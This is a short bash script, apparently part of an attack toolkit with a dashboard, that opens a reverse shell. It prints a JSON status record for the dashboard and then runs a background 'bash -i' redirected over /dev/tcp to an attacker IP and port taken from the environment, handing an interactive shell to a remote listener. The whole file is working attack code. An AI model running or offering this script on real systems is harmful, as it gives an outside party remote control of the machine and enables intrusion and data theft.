#!/bin/bash
# Reverse shell script
# Dynamic ATTACKER_IP from environment variable

ATTACKER_IP="${ATTACKER_IP:-192.168.1.10}"
PORT="4445"

echo "[*] Starting reverse shell to $ATTACKER_IP:$PORT..."

# Output JSON for dashboard FIRST
python3 - "$ATTACKER_IP" "$PORT" << 'PYEOF'
import json, datetime, sys

attacker_ip, port = sys.argv[1], sys.argv[2]

result = {
    "script": "atk_shell.sh",
    "timestamp": datetime.datetime.now().isoformat(),
    "status": "launched",
    "sections": {
        "reverse_shell": {
            "target": attacker_ip,
            "port": int(port),
            "status": "Connecting...",
            "message": "Check Shell Listener tab in Dashboard"
        }
    }
}

print(json.dumps(result))
PYEOF

# Wait 2 seconds for JSON to be sent
sleep 2

# Start reverse shell in background
bash -i >& /dev/tcp/$ATTACKER_IP/$PORT 0>&1 &